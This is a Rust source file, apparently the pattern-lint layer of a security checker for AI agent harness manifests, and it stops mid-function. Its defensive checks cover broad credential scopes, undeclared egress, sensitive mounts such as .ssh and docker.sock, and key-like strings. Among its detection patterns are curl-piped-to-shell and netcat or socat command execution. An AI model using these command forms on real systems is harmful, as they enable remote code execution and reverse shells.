//! Pattern lint rules E001–E012 and W001–W008 (design document §6.1).
//!
//! `HARNESS-E008` / `HARNESS-E009` / `HARNESS-E011` live in their own modules;
//! this module holds the rest of the pattern layer. `HARNESS-E012` needs a
//! capability diff and is invoked separately from [`super::check_plan`].

use std::fs;
use std::path::{Component, Path, PathBuf};

use super::Input;
use crate::capability::CapabilityDiff;
use crate::diagnostic::{Diagnostic, RuleId};
use crate::manifest::interpolation::{Piece, Text};
use crate::manifest::model::{
    Approval, ApprovalDefault, CredentialSource, Draft, FsAccess, Inject, Lifetime, NetworkAccess,
    Reversibility, Tool,
};
use crate::manifest::path::FieldPath;
use crate::manifest::values::Date;

/// Known credential-value prefixes (§6.1 HARNESS-E010).
const SECRET_PREFIXES: &[&str] = &[
    "sk-",
    "sk-ant-",
    "AKIA",
    "ASIA",
    "ghp_",
    "gho_",
    "ghu_",
    "ghs_",
    "ghr_",
    "xoxb-",
    "xoxp-",
    "xoxa-",
    "xoxs-",
    "ya29.",
    "AIza",
    "-----BEGIN ",
];

/// Cost above this USD amount warns (HARNESS-W006).
const COST_WARN_USD: f64 = 100.0;

/// Dangerous path fragments (HARNESS-E006).
/// FIX-004: Expanded to include /etc, docker.sock, .git, .harness, path escape via ..
fn is_dangerous_mount(path: &str) -> bool {
    let p = path.trim();
    if p == "/" || p == "~" {
        return true;
    }
    let lower = p.to_ascii_lowercase();

    // Path escape via .. (normalized or not)
    if p.contains("..") {
        return true;
    }

    // Sensitive system directories
    lower == "/home"
        || lower.starts_with("/home/")
        || lower.starts_with("~/")
        || lower.contains("/.ssh")
        || lower.contains("/.aws")
        || lower.contains("/.gnupg")
        || lower.contains("/.kube")
        // FIX-004: Additional dangerous paths
        || lower == "/etc"
        || lower.starts_with("/etc/")
        || lower.contains("docker.sock")
        || lower.contains("/.git")
        || lower == ".git"
        || lower.starts_with(".git/")
        || lower.contains("/.harness")
        || lower == ".harness"
        || lower.starts_with(".harness/")
        || system_dir(&lower)
}

/// Absolute system directories. A declared path under one of these is E006.
/// `/private/etc` (macOS) is judged as `/etc`.
const SYSTEM_DIR_PREFIXES: &[&str] = &[
    "/proc", "/sys", "/dev", "/run", "/var", "/usr", "/bin", "/root", "/etc", "/home",
];

fn system_dir(path: &str) -> bool {
    let normalized = path
        .strip_prefix("/private")
        .filter(|rest| rest.is_empty() || rest.starts_with('/'))
        .map_or(path, |rest| if rest.is_empty() { "/" } else { rest });
    SYSTEM_DIR_PREFIXES.iter().any(|prefix| {
        normalized == *prefix
            || (normalized.starts_with(prefix)
                && normalized.as_bytes().get(prefix.len()) == Some(&b'/'))
    })
}

/// True when `declared` is dangerous as written, or when resolving it from
/// `base` (following symlinks; missing tails keep the resolved parent) lands
/// on a dangerous path. Paths that stay inside `base` are allowed unless they
/// name a sensitive entry such as `.harness` or `docker.sock`.
fn mount_is_dangerous(base: Option<&Path>, declared: &str) -> bool {
    if is_dangerous_mount(declared) {
        return true;
    }
    let Some(base) = base else {
        return false;
    };
    let resolved = resolve_declared_path(base, declared);
    let base_real = fs::canonicalize(base).unwrap_or_else(|_| base.to_path_buf());
    if sensitive_resolved(&resolved) {
        return true;
    }
    if resolved.starts_with(&base_real) {
        return false;
    }
    let text = resolved.to_string_lossy();
    is_dangerous_mount(text.as_ref())
}

fn sensitive_resolved(path: &Path) -> bool {
    let text = path.to_string_lossy().to_ascii_lowercase();
    text.contains("docker.sock")
        || text.contains("/.harness")
        || text.ends_with("/.harness")
        || text.contains("/.git/")
        || text.ends_with("/.git")
        || text.contains("/.ssh")
        || text.contains("/.aws")
        || text.contains("/.gnupg")
        || text.contains("/.kube")
}

fn resolve_declared_path(base: &Path, declared: &str) -> PathBuf {
    let declared_path = Path::new(declared);
    let joined = if declared_path.is_absolute() {
        declared_path.to_path_buf()
    } else {
        base.join(declared_path)
    };
    follow_symlinks(&joined, 0)
}

fn follow_symlinks(path: &Path, depth: u32) -> PathBuf {
    if depth > 32 {
        return path.to_path_buf();
    }
    let mut resolved = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Prefix(prefix) => resolved.push(prefix.as_os_str()),
            Component::RootDir => resolved.push(component.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                resolved.pop();
            }
            Component::Normal(part) => {
                resolved.push(part);
                if let Ok(meta) = fs::symlink_metadata(&resolved)
                    && meta.file_type().is_symlink()
                    && let Ok(target) = fs::read_link(&resolved)
                {
                    let parent = resolved
                        .parent()
                        .map_or_else(|| PathBuf::from("/"), Path::to_path_buf);
                    resolved.pop();
                    let next = if target.is_absolute() {
                        target
                    } else {
                        parent.join(target)
                    };
                    resolved = follow_symlinks(&next, depth.saturating_add(1));
                }
            }
        }
    }
    resolved
}

/// FIX-016: Expanded to include root, owner, write-all, full, trailing :*
fn scope_too_broad(scope: &str) -> bool {
    let s = scope.to_ascii_lowercase();
    s.contains("admin")
        || s.contains("*:*")
        || s.contains("full-access")
        || s.contains("full_access")
        || s == "*"
        || s.contains(":write:all")
        // FIX-016: Additional broad scope patterns
        || s.contains("root")
        || s.contains("owner")
        || s.contains("write-all")
        || s == "full"
        || s.starts_with("full:")
        || s.contains(":full")
        || s.ends_with(":*")
        || s.contains("superuser")
}

fn looks_like_secret(text: &str) -> bool {
    SECRET_PREFIXES.iter().any(|p| text.contains(p))
}

fn host_is_wildcard(host: &str) -> bool {
    host == "*" || host.starts_with("*.")
}

/// HARNESS-E001: tool permissions exceed what the runtime declares.
pub(super) fn e001(input: Input<'_>) -> Vec<Diagnostic> {
    let m = input.manifest;
    let egress_empty = m.runtime.network.egress.is_empty();
    let mut out = Vec::new();
    for (i, tool) in m.tools.iter().enumerate() {
        let path = FieldPath::root()
            .field("tools")
            .index(i)
            .field("permissions");
        if tool.permissions.network == NetworkAccess::EgressDeclared && egress_empty {
            out.push(Diagnostic::new(
                RuleId::ToolPermissionExceedsRuntime,
                path.field("network"),
                format!(
                    "tool {} の permissions.network が egress-declared ですが、runtime.network.egress が空です。接続先が無いのにネットワーク権限だけが付いています。",
                    tool.name
                ),
                "runtime.network.egress に接続先を追加するか、permissions.network を none にしてください。",
            ));
        }
        if matches!(
            tool.permissions.filesystem,
            FsAccess::ReadOnly | FsAccess::ReadWrite
        ) && m.runtime.filesystem.workspace.mode == FsAccess::NoAccess
            && m.runtime.filesystem.mounts.is_empty()
        {
            out.push(Diagnostic::new(
                RuleId::ToolPermissionExceedsRuntime,
                path.field("filesystem"),
                format!(
                    "tool {} の permissions.filesystem が {} ですが、workspace が none で追加マウントもありません。",
                    tool.name,
                    match tool.permissions.filesystem {
                        FsAccess::ReadOnly => "read-only",
                        FsAccess::ReadWrite => "read-write",
                        FsAccess::NoAccess => "none",
                    }
                ),
                "workspace か mounts を用意するか、permissions.filesystem を none にしてください。",
            ));
        }
    }
    out
}

/// HARNESS-E002: irreversible tool without approval.
pub(super) fn e002(input: Input<'_>) -> Vec<Diagnostic> {
    input
        .manifest
        .tools
        .iter()
        .enumerate()
        .filter(|(_, tool)| {
            tool.permissions.irreversible == Reversibility::Irreversible
                && tool.approval == Approval::NotRequired
        })
        .map(|(i, tool)| {
            Diagnostic::new(
                RuleId::IrreversibleWithoutApproval,
                FieldPath::root()
                    .field("tools")
                    .index(i)
                    .field("approval"),
                format!(
                    "permissions.irreversible=true ですが tool {} の approval が required ではありません。",
                    tool.name
                ),
                "approval: required を追加してください。",
            )
        })
        .collect()
}

/// HARNESS-E003: credential scope too broad.
pub(super) fn e003(input: Input<'_>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    for (i, cred) in input.manifest.credentials.iter().enumerate() {
        if scope_too_broad(&cred.scope.0) {
            out.push(Diagnostic::new(
                RuleId::CredentialScopeTooBroad,
                FieldPath::root()
                    .field("credentials")
                    .index(i)
                    .field("scope"),
                format!(
                    "credential {} の scope \"{}\" は広すぎます（admin / *:* / full-access 等）。",
                    cred.name, cred.scope
                ),
                "必要最小限のスコープ文字列に書き換えてください。",
            ));
        }
    }
    // requires_scope vs credential scope: if tool lists requires_scope and
    // a bound credential's scope is a known-broad pattern already caught;
    // additionally warn when credential scope clearly doesn't cover requires.
    for (ti, tool) in input.manifest.tools.iter().enumerate() {
        if tool.requires_scope.is_empty() {
            continue;
        }
        for (ci, cred_name) in tool.credentials.iter().enumerate() {
            let Some((_, cred)) = input.references.credential(cred_name) else {
                continue;
            };
            for req in &tool.requires_scope {
                if scope_too_broad(&cred.scope.0) {
                    continue; // already reported on the credential
                }
                if !cred.scope.0.contains(req.0.as_str()) && req.0 != cred.scope.0 {
                    out.push(Diagnostic::new(
                        RuleId::CredentialScopeTooBroad,
                        FieldPath::root()
                            .field("tools")
                            .index(ti)
                            .field("credentials")
                            .index(ci),
                        format!(
                            "tool {} は requires_scope に \"{}\" を求めますが、credential {} の scope は \"{}\" です。",
                            tool.name, req, cred.name, cred.scope
                        ),
                        "credential の scope を tool が必要とする範囲に合わせるか、別の credential を渡してください。",
                    ));
                }
            }
        }
    }
    out
}

/// HARNESS-E004: destination not declared as egress.
pub(super) fn e004(input: Input<'_>) -> Vec<Diagnostic> {
    let m = input.manifest;
    let declared: Vec<String> = m
        .runtime
        .network
        .egress
        .iter()
        .map(|e| normalize_host(e.host.text().as_str()))
        .collect();
    let mut out = Vec::new();
    if let Some(endpoint) = &m.model.endpoint
        && let Some(host) = url_host(endpoint.text().as_str())
        && !declared.iter().any(|d| d == &normalize_host(&host))
    {
        out.push(Diagnostic::new(
            RuleId::UndeclaredEgress,
            FieldPath::root().field("model").field("endpoint"),
            format!("model.endpoint のホスト {host} が runtime.network.egress にありません。"),
            format!("runtime.network.egress に host: {host} を追加してください。"),
        ));
    }
    for (i, tool) in m.tools.iter().enumerate() {
        if let crate::manifest::model::ToolSource::Http { url } = &tool.source
            && let Some(host) = url_host(url.text().as_str())
            && !declared.iter().any(|d| d == &normalize_host(&host))
        {
            out.push(Diagnostic::new(
                RuleId::UndeclaredEgress,
                FieldPath::root().field("tools").index(i).field("url"),
                format!(
                    "tool {} の url のホスト {host} が runtime.network.egress にありません。",
                    tool.name
                ),
                format!("runtime.network.egress に host: {host} を追加してください。"),
            ));
        }
    }
    if let Some(obs) = &m.observability
        && let Some(host) = observability_egress_host(&obs.traces)
        && !declared.iter().any(|item| item == &host)
    {
        out.push(Diagnostic::new(
            RuleId::UndeclaredEgress,
            FieldPath::root()
                .field("observability")
                .field("traces")
                .field("host"),
            format!(
                "observability.traces のホスト {host} が runtime.network.egress にありません。"
            ),
            format!("runtime.network.egress に host: {host} を追加してください。"),
        ));
    }
    out
}

fn observability_egress_host(traces: &crate::manifest::model::Traces) -> Option<String> {
    if let Some(host) = &traces.host {
        let normalized = normalize_host(host.as_str());
        return (!normalized.is_empty()).then_some(normalized);
    }
    traces
        .endpoint
        .as_ref()
        .and_then(|endpoint| url_host(endpoint.as_str()))
        .map(|host| normalize_host(&host))
}

fn url_host(url: &str) -> Option<String> {
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))?;
    let host = rest.split(['/', '?', '#', ':']).next()?;
    if host.is_empty() {
        None
    } else {
        Some(host.to_owned())
    }
}

/// HARNESS-E005: egress wildcard.
pub(super) fn e005(input: Input<'_>) -> Vec<Diagnostic> {
    input
        .manifest
        .runtime
        .network
        .egress
        .iter()
        .enumerate()
        .filter(|(_, e)| host_is_wildcard(e.host.text().as_str()))
        .map(|(i, e)| {
            Diagnostic::new(
                RuleId::EgressWildcard,
                FieldPath::root()
                    .field("runtime")
                    .field("network")
                    .field("egress")
                    .index(i)
                    .field("host"),
                format!(
                    "egress の host \"{}\" はワイルドカードです。到達可能なホストが不定になります。",
                    e.host.text()
                ),
                "具体的なホスト名に書き換えるか、正当な理由がある場合のみ waiver を付けてください。",
            )
        })
        .collect()
}

/// HARNESS-E006: dangerous mount.
pub(super) fn e006(input: Input<'_>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    let workspace = &input.manifest.runtime.filesystem.workspace;
    if mount_is_dangerous(input.base_dir, workspace.path.as_str()) {
        out.push(Diagnostic::new(
            RuleId::DangerousMount,
            FieldPath::root()
                .field("runtime")
                .field("filesystem")
                .field("workspace")
                .field("path"),
            format!(
                "workspace の path \"{}\" は危険なマウント先です。",
                workspace.path
            ),
            "./workspace のようなプロジェクト内の相対パスにしてください。",
        ));
    }
    for (i, mount) in input.manifest.runtime.filesystem.mounts.iter().enumerate() {
        if mount_is_dangerous(input.base_dir, mount.path.as_str()) {
            out.push(Diagnostic::new(
                RuleId::DangerousMount,
                FieldPath::root()
                    .field("runtime")
                    .field("filesystem")
                    .field("mounts")
                    .index(i)
                    .field("path"),
                format!(
                    "mounts[{i}] の path \"{}\" は危険なマウント先です（ホーム全体、.ssh、.aws 等）。",
                    mount.path
                ),
                "機密ディレクトリ以外の、必要なパスだけをマウントしてください。",
            ));
        }
    }
    out
}

/// HARNESS-E007: untrusted reader with external sender without approval.
pub(super) fn e007(input: Input<'_>) -> Vec<Diagnostic> {
    let tools = &input.manifest.tools;
    let readers: Vec<(usize, &Tool<Draft>)> = tools
        .iter()
        .enumerate()
        .filter(|(_, t)| t.input_trust == crate::manifest::model::InputTrust::Untrusted)
        .collect();
    let senders: Vec<(usize, &Tool<Draft>)> = tools
        .iter()
        .enumerate()
        .filter(|(_, t)| {
            t.permissions.irreversible == Reversibility::Irreversible
                && t.permissions.network == NetworkAccess::EgressDeclared
                && t.approval == Approval::NotRequired
        })
        .collect();
    let mut out = Vec::new();
    for (ri, reader) in &readers {
        for (si, sender) in &senders {
            if ri == si {
                continue;
            }
            let mut d = Diagnostic::new(
                RuleId::UntrustedReaderWithExternalSender,
                FieldPath::root()
                    .field("tools")
                    .index(*ri)
                    .field("input_trust"),
                format!(
                    "{} は untrusted な入力を読み、{} は外部送信できます。入力中の指示で送信が誘発される経路（prompt injection）が成立します。",
                    reader.name, sender.name
                ),
                format!(
                    "{} に approval: required を付けるか、{} と {} を別エージェントに分けてください。",
                    sender.name, reader.name, sender.name
                ),
            );
            d = d.with_related(vec![FieldPath::root().field("tools").index(*si)]);
            out.push(d);
        }
    }
    if let Some(ctx) = &input.manifest.context
        && ctx.memory.untrusted_write == crate::manifest::model::UntrustedWrite::Allow
        && !senders.is_empty()
    {
        out.push(Diagnostic::new(
            RuleId::UntrustedReaderWithExternalSender,
            FieldPath::root()
                .field("context")
                .field("memory")
                .field("untrusted_write"),
            "untrusted_write: allow と、承認なしの外部送信toolが同居しています。",
            "untrusted_write: deny にするか、外部送信toolに approval: required を付けてください。",
        ));
    }
    out
}

/// Extra E008: limit values that are not positive.
pub(super) fn e008_nonpositive(input: Input<'_>) -> Vec<Diagnostic> {
    let Some(limits) = &input.manifest.limits else {
        return Vec::new();
    };
    let mut out = Vec::new();
    if let Some(usd) = limits.cost.per_task_usd
        && usd.get() <= 0.0
    {
        out.push(Diagnostic::new(
            RuleId::MissingLimit,
            FieldPath::root()
                .field("limits")
                .field("cost")
                .field("per_task_usd"),
            format!(
                "limits.cost.per_task_usd が {} です。0以下では暴走を止められません。",
                usd.get()
            ),
            "正の数（例: 2.00）を書いてください。",
        ));
    }
    // FIX-015: Check time.per_task is positive
    if let Some(duration) = limits.time.per_task
        && duration.seconds() == 0
    {
        out.push(Diagnostic::new(
            RuleId::MissingLimit,
            FieldPath::root()
                .field("limits")
                .field("time")
                .field("per_task"),
            "limits.time.per_task が 0 です。0以下では暴走を止められません。",
            "正の時間（例: 30m）を書いてください。",
        ));
    }
    // FIX-015: Check tool_calls.per_task is positive
    if limits.tool_calls.per_task == 0 {
        out.push(Diagnostic::new(
            RuleId::MissingLimit,
            FieldPath::root()
                .field("limits")
                .field("tool_calls")
                .field("per_task"),
            "limits.tool_calls.per_task が 0 です。0以下では暴走を止められません。",
            "正の数（例: 200）を書いてください。",
        ));
    }
    out
}

/// HARNESS-E010: credential-like values written in the manifest.
/// FIX-006: Extended to scan metadata.description, command args, urls.
pub(super) fn e010(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::{CommandSpec, ToolSource};
    let mut out = Vec::new();

    // Scan credential source values
    for (i, cred) in input.manifest.credentials.iter().enumerate() {
        let texts: Vec<(&str, String)> = match &cred.source {
            CredentialSource::Env { var } => vec![("env", var.as_str().to_owned())],
            CredentialSource::File { path } => vec![("path", path.as_str().to_owned())],
            CredentialSource::VaultRef { reference } => {
                vec![("ref", reference.as_str().to_owned())]
            }
        };
        for (field, value) in texts {
            if looks_like_secret(&value) {
                out.push(Diagnostic::new(
                    RuleId::CredentialValueInManifest,
                    FieldPath::root()
                        .field("credentials")
                        .index(i)
                        .field(field),
                    format!(
                        "credential {} の {field} に APIキーらしい文字列が含まれています。値を宣言に書いてはいけません。",
                        cred.name
                    ),
                    "環境変数名やファイルパスの参照だけを書き、値そのものは宣言の外に置いてください。",
                ));
            }
        }
    }

    // FIX-006: Scan metadata.description
    if looks_like_secret(input.manifest.metadata.description.as_str()) {
        out.push(Diagnostic::new(
            RuleId::CredentialValueInManifest,
            FieldPath::root().field("metadata").field("description"),
            "metadata.description に APIキーらしい文字列が含まれています。",
            "秘密情報を description から削除してください。",
        ));
    }

    // Scan tool descriptions, command args, and urls
    for (i, tool) in input.manifest.tools.iter().enumerate() {
        let tool_path = FieldPath::root().field("tools").index(i);

        // Tool description
        if looks_like_secret(tool.description.as_str()) {
            out.push(Diagnostic::new(
                RuleId::CredentialValueInManifest,
                tool_path.field("description"),
                format!(
                    "tool {} の description に APIキーらしい文字列が含まれています。",
                    tool.name
                ),
                "秘密情報を description から削除してください。",
            ));
        }

        // FIX-006: Scan command args
        match &tool.source {
            ToolSource::Mcp { command } | ToolSource::Local { command } => {
                let args_to_check: Vec<&str> = match command {
                    CommandSpec::Argv(argv) => argv.args.iter().map(Text::as_str).collect(),
                    CommandSpec::Shell(text) => vec![text.as_str()],
                };
                for (arg_idx, arg) in args_to_check.iter().enumerate() {
                    if looks_like_secret(arg) {
                        out.push(Diagnostic::new(
                            RuleId::CredentialValueInManifest,
                            tool_path.field("command"),
                            format!(
                                "tool {} の command引数[{}] に APIキーらしい文字列が含まれています。",
                                tool.name, arg_idx
                            ),
                            "秘密情報をコマンド引数から削除し、環境変数やファイル経由で渡してください。",
                        ));
                    }
                }
            }
            // FIX-006: Scan HTTP tool URLs
            ToolSource::Http { url } => {
                if looks_like_secret(url.text().as_str()) {
                    out.push(Diagnostic::new(
                        RuleId::CredentialValueInManifest,
                        tool_path.field("url"),
                        format!(
                            "tool {} の url に APIキーらしい文字列が含まれています。",
                            tool.name
                        ),
                        "秘密情報をURLから削除し、認証は credential 経由で渡してください。",
                    ));
                }
            }
        }
    }
    out
}

/// HARNESS-E012: new approval-bypass in the capability diff (plan only).
pub(super) fn e012(diff: &CapabilityDiff) -> Vec<Diagnostic> {
    diff.added_approval_bypasses()
        .into_iter()
        .map(|cap| {
            let tool = cap
                .as_str()
                .strip_prefix("approval-bypass:")
                .unwrap_or(cap.as_str());
            Diagnostic::new(
                RuleId::NewApprovalBypass,
                FieldPath::root().field("tools"),
                format!("承認なしで実行できる不可逆な作用 {cap} が追加されます（tool {tool}）。"),
                format!(
                    "tools の {tool} に approval: required を付けてから再度 plan してください。"
                ),
            )
        })
        .collect()
}

/// Warnings W001–W008.
pub(super) fn warnings(input: Input<'_>) -> Vec<Diagnostic> {
    let m = input.manifest;
    let mut out = credential_warnings(m);
    out.extend(runtime_warnings(m));
    out
}

fn credential_warnings(m: &crate::manifest::model::Manifest<Draft>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    for (i, cred) in m.credentials.iter().enumerate() {
        if cred.inject == Inject::Env {
            out.push(Diagnostic::new(
                RuleId::CredentialInjectedAsEnv,
                FieldPath::root()
                    .field("credentials")
                    .index(i)
                    .field("inject"),
                format!(
                    "credential {} の inject が env です。プロセス環境から読めます。",
                    cred.name
                ),
                "base URL を向け替えられる SDK なら preset 付きの inject: egress-proxy を使い、向け替えできないツールはこの警告を受け入れてください。",
            ));
        }
        if matches!(cred.lifetime, Lifetime::LongLived) {
            out.push(Diagnostic::new(
                RuleId::LongLivedCredential,
                FieldPath::root()
                    .field("credentials")
                    .index(i)
                    .field("lifetime"),
                format!(
                    "credential {} の lifetime が long-lived です。漏洩時の被害が大きくなります。",
                    cred.name
                ),
                "session または short-lived への短命化を検討してください。",
            ));
        }
        if matches!(cred.source, CredentialSource::VaultRef { .. }) {
            out.push(Diagnostic::new(
                RuleId::UnresolvedVaultRef,
                FieldPath::root()
                    .field("credentials")
                    .index(i)
                    .field("ref"),
                format!(
                    "credential {} は vault-ref ですが、MVP では解決できません。",
                    cred.name
                ),
                "apply 時に解決できるよう、後続版での vault 連携を待つか、source: env / file を使ってください。",
            ));
        }
    }
    out
}

fn runtime_warnings(m: &crate::manifest::model::Manifest<Draft>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    let image = m.runtime.image.text().as_str();
    if image_tag_is_latest(image) {
        out.push(Diagnostic::new(
            RuleId::LatestImageTag,
            FieldPath::root().field("runtime").field("image"),
            format!("イメージ \"{image}\" のタグが latest です。再現性が落ちます。"),
            "固定バージョンのタグかダイジェストを指定してください。",
        ));
    }

    if m.approvals.default == ApprovalDefault::Disabled {
        out.push(Diagnostic::new(
            RuleId::ApprovalsDisabled,
            FieldPath::root().field("approvals").field("default"),
            "approvals.default が none です。承認の既定が無効です。",
            "required-for-irreversible または required-for-all を検討してください。",
        ));
    }

    let untrusted = m
        .tools
        .iter()
        .any(|t| t.input_trust == crate::manifest::model::InputTrust::Untrusted);
    if m.runtime.filesystem.workspace.mode == FsAccess::ReadWrite && untrusted {
        out.push(Diagnostic::new(
            RuleId::WritableWorkspaceWithUntrustedTool,
            FieldPath::root()
                .field("runtime")
                .field("filesystem")
                .field("workspace")
                .field("mode"),
            "workspace が read-write で、untrusted な tool があります。汚染されたファイルが残る経路があります。",
            "workspace を read-only にするか、untrusted tool を分離してください。",
        ));
    }

    if let Some(limits) = &m.limits
        && let Some(usd) = limits.cost.per_task_usd
        && usd.get() > COST_WARN_USD
    {
        out.push(Diagnostic::new(
            RuleId::CostLimitTooHigh,
            FieldPath::root()
                .field("limits")
                .field("cost")
                .field("per_task_usd"),
            format!(
                "limits.cost.per_task_usd が {} で、閾値 {COST_WARN_USD} を超えています。",
                usd.get()
            ),
            "意図した上限か確認し、必要なら下げてください。",
        ));
    }

    if m.boundary.is_none() {
        out.push(Diagnostic::new(
            RuleId::BoundaryNotConfigured,
            FieldPath::root().field("boundary"),
            "boundary.ref がありません。組織・チームの上限に対する subset 解析を行っていません。",
            "boundary:\n  ref: ./boundary.yaml\nを追加し、組織の上限ファイルを用意してください。",
        ));
    }
    out
}

fn image_tag_is_latest(image: &str) -> bool {
    let name = image.rsplit('/').next().unwrap_or(image);
    match name.rsplit_once('@') {
        Some(_) => false,
        None => name
            .rsplit_once(':')
            .is_some_and(|(_, tag)| tag == "latest"),
    }
}

/// FIX-005: Extended shell detection patterns
#[cfg(test)]
fn is_shell_interpreter(prog: &str) -> bool {
    matches!(
        prog,
        "sh" | "bash" | "/bin/sh" | "/bin/bash" | "zsh" | "/bin/zsh"
    )
}

/// FIX-005: Check for inline code execution patterns
#[cfg(test)]
fn has_inline_code_flag(prog: &str, args: &[impl AsRef<str>]) -> bool {
    let prog_base = prog.rsplit('/').next().unwrap_or(prog);
    match prog_base {
        "sh" | "bash" | "zsh" => args.iter().any(|a| a.as_ref() == "-c"),
        "python" | "python3" | "python2" => args.iter().any(|a| a.as_ref() == "-c"),
        "node" | "nodejs" => args
            .iter()
            .any(|a| a.as_ref() == "-e" || a.as_ref() == "--eval"),
        "ruby" => args.iter().any(|a| a.as_ref() == "-e"),
        "perl" => args.iter().any(|a| a.as_ref() == "-e"),
        _ => false,
    }
}

/// FIX-005: Check for shell invocation via env/xargs/find/awk patterns
#[cfg(test)]
fn has_shell_invocation_pattern(prog: &str, args: &[impl AsRef<str>]) -> bool {
    let prog_base = prog.rsplit('/').next().unwrap_or(prog);

    // env bash / env sh
    if prog_base == "env" {
        return args.iter().any(|a| {
            let arg = a.as_ref();
            is_shell_interpreter(arg)
        });
    }

    // xargs sh / xargs bash
    if prog_base == "xargs" {
        return args.iter().any(|a| {
            let arg = a.as_ref();
            is_shell_interpreter(arg)
        });
    }

    // find -exec sh / find -exec bash
    if prog_base == "find" {
        let args_str: Vec<&str> = args.iter().map(AsRef::as_ref).collect();
        for (i, arg) in args_str.iter().enumerate() {
            if (*arg == "-exec" || *arg == "-execdir")
                && let Some(next) = args_str.get(i + 1)
                && is_shell_interpreter(next)
            {
                return true;
            }
        }
    }

    // awk with system() call
    if prog_base == "awk" || prog_base == "gawk" || prog_base == "mawk" {
        return args.iter().any(|a| {
            let arg = a.as_ref();
            arg.contains("system(")
        });
    }

    false
}

/// FIX-005: Check for curl piping to shell patterns in command text
fn has_curl_pipe_pattern(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    // curl ... | sh / curl ... | bash
    (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh")
            || lower.contains("|sh")
            || lower.contains("| bash")
            || lower.contains("|bash")
            || lower.contains("| /bin/sh")
            || lower.contains("| /bin/bash"))
}

fn program_base(prog: &str) -> &str {
    prog.rsplit(['/', '\\']).next().unwrap_or(prog)
}

/// Whether an argv would run a shell, an interpreter, a remote fetch, or a
/// wrapper whose payload does. Static and incomplete on purpose: boundary
/// and the sandbox are the control that actually holds.
fn argv_executes_code(argv: &[&str]) -> bool {
    argv_executes_code_depth(argv, 0)
}

fn argv_executes_code_depth(argv: &[&str], depth: u32) -> bool {
    if argv.is_empty() || depth > 8 {
        return false;
    }
    let prog = program_base(argv[0]);
    let rest = &argv[1..];
    if interpreter_inline(prog, rest) || utility_executes(prog, rest) {
        return true;
    }
    wrapper_payload(prog, rest)
        .is_some_and(|payload| argv_executes_code_depth(payload, depth.saturating_add(1)))
}

fn interpreter_inline(prog: &str, args: &[&str]) -> bool {
    let has = |flag: &str| args.contains(&flag);
    match prog {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash" | "csh" | "tcsh" | "fish" => true,
        "python" | "python3" | "python2" => has("-c"),
        "node" | "nodejs" => has("-e") || has("--eval"),
        "ruby" | "perl" | "lua" | "luajit" | "osascript" => has("-e"),
        "php" => has("-r"),
        "powershell" | "pwsh" => args.iter().any(|arg| {
            let lower = arg.to_ascii_lowercase();
            matches!(
                lower.as_str(),
                "-command" | "-c" | "-encodedcommand" | "-enc"
            )
        }),
        "deno" => args
            .first()
            .is_some_and(|arg| *arg == "eval" || *arg == "repl"),
        _ => false,
    }
}

fn utility_executes(prog: &str, args: &[&str]) -> bool {
    match prog {
        "curl" | "wget" | "ssh" => true,
        "awk" | "gawk" | "mawk" => args.iter().any(|arg| {
            arg.contains("system(") || *arg == "/dev/stdin" || (*arg == "-" && args.contains(&"-f"))
        }),
        "sed" => args.iter().any(|arg| *arg == "e" || arg.starts_with("e ")),
        "vim" | "vi" | "nvim" | "ex" => args.iter().any(|arg| *arg == "-c" || arg.starts_with('+')),
        "git" => args.windows(2).any(|pair| {
            pair[0] == "-c"
                && (pair[1].contains("pager")
                    || pair[1].contains('!')
                    || pair[1].contains("alias."))
        }),
        "make" => args
            .windows(2)
            .any(|pair| pair[0] == "-f" && pair[1] == "-"),
        "tar" => args
            .iter()
            .any(|arg| *arg == "--to-command" || arg.starts_with("--to-command=")),
        "nc" | "ncat" | "netcat" => args.iter().any(|arg| *arg == "-e" || *arg == "-c"),
        "socat" => args.iter().any(|arg| {
            let upper = arg.to_ascii_uppercase();
            upper.contains("EXEC:") || upper.contains("SYSTEM:")
        }),
        _ => false,
    }
}

fn wrapper_payload<'a>(prog: &str, args: &'a [&'a str]) -> Option<&'a [&'a str]> {
    match prog {
        "env" => Some(skip_env_assignments(args)),
        "command" | "nohup" | "setsid" => Some(skip_flags(args, &[])),
        "exec" => Some(skip_flags(args, &["-a", "-c"])),
        "nice" => Some(skip_flags(args, &["-n"])),
        "stdbuf" => Some(skip_flags(args, &["-i", "-o", "-e"])),
        "timeout" => Some(skip_timeout(args)),
        "xargs" => Some(skip_flags(
            args,
            &[
                "-I", "-J", "-L", "-n", "-P", "-s", "-E", "-e", "-d", "-a", "-l", "-i",
            ],
        )),
        "find" => find_exec(args),
        "busybox" => Some(args),
        _ => None,
    }
}

fn skip_env_assignments<'a>(args: &'a [&'a str]) -> &'a [&'a str] {
    let mut index = 0;
    while index < args.len() {
        let arg = args[index];
        if arg == "--" {
            return &args[index + 1..];
        }
        if arg == "-u" || arg == "-C" {
            index = index.saturating_add(2);
            continue;
        }
        if arg.starts_with('-') {
            index = index.saturating_add(1);
            continue;
        }
        if arg.contains('=') {
            index = index.saturating_add(1);
            continue;
        }
        break;
    }
    &args[index..]
}

fn skip_timeout<'a>(args: &'a [&'a str]) -> &'a [&'a str] {
    let mut index = 0;
    while index < args.len() {
        let arg = args[index];
        if arg == "--" {
            return &args[index + 1..];
        }
        if arg == "-k" || arg == "-s" || arg == "--signal" || arg == "--kill-after" {
            index = index.saturating_add(2);
            continue;
        }
        if arg.starts_with('-') {
            index = index.saturating_add(1);
            continue;
        }
        return &args[index + 1..];
    }
    &[]
}

fn skip_flags<'a>(args: &'a [&'a str], valued: &[&str]) -> &'a [&'a str] {
    let mut index = 0;
    while index < args.len() {
        let arg = args[index];
        if arg == "--" {
            return &args[index + 1..];
        }
        if arg.starts_with('-') && arg != "-" {
            if valued.contains(&arg) {
                index = index.saturating_add(2);
            } else {
                index = index.saturating_add(1);
            }
            continue;
        }
        break;
    }
    &args[index..]
}

fn find_exec<'a>(args: &'a [&'a str]) -> Option<&'a [&'a str]> {
    args.iter().enumerate().find_map(|(index, arg)| {
